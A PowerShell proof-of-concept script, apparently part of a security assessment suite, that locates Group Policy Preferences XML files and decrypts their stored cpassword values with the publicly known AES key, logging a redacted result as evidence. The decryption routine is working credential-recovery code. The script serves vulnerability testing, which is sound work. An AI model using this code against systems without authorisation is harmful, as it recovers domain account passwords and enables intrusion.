. "$PSScriptRoot\..\_common.ps1"
Write-Host "`n[14] GPP Password PoC`n" -ForegroundColor Cyan

function Decrypt-GppPassword {
    param([string]$Cpassword)
    try {
        $key = [byte[]](0x4e,0x99,0x06,0xe8,0x4c,0xf4,0xaa,0x2d,0x0a,0xc4,0xfc,0x90,0x88,0x46,0xe7,0x4b,0x48,0x05,0xb3,0x9d,0x45,0x23,0x2a,0x53,0x24,0xed,0x9a,0xe6,0xc1,0xab,0xd9,0x62)
        $enc = [Convert]::FromBase64String($Cpassword)
        $aes = New-Object System.Security.Cryptography.AesCryptoServiceProvider
        $aes.Key = $key; $aes.IV = $key[0..15]; $aes.Mode = "CBC"; $aes.Padding = "PKCS7"
        $dec = $aes.CreateDecryptor().TransformFinalBlock($enc, 0, $enc.Length)
        return [System.Text.Encoding]::Unicode.GetString($dec)
    } catch { return "[decrypt failed]" }
}

$hits = & "$PSScriptRoot\check.ps1"
if (-not $hits) { exit 0 }

$report = @()
foreach ($h in $hits | Select-Object -First 3) {
    [xml]$xml = Get-Content $h.Path -EA SilentlyContinue
    $nodes = $xml.SelectNodes("//*[@cpassword]")
    foreach ($n in $nodes) {
        $plain = Decrypt-GppPassword $n.cpassword
        $user = if ($n.newName) { $n.newName } elseif ($n.userName) { $n.userName } else { "unknown" }
        $report += "File: $($h.Path) | User: $user | Password: [REDACTED in log]"
        Write-PocResult "VULN: GPP account found — decrypt offline (password redacted in output)" "VULN"
    }
}
$marker = Write-PocProof -Scenario "14-gpp-passwords" -Extra ($report -join "`n")
Write-PocResult "Proof: $marker" "INFO"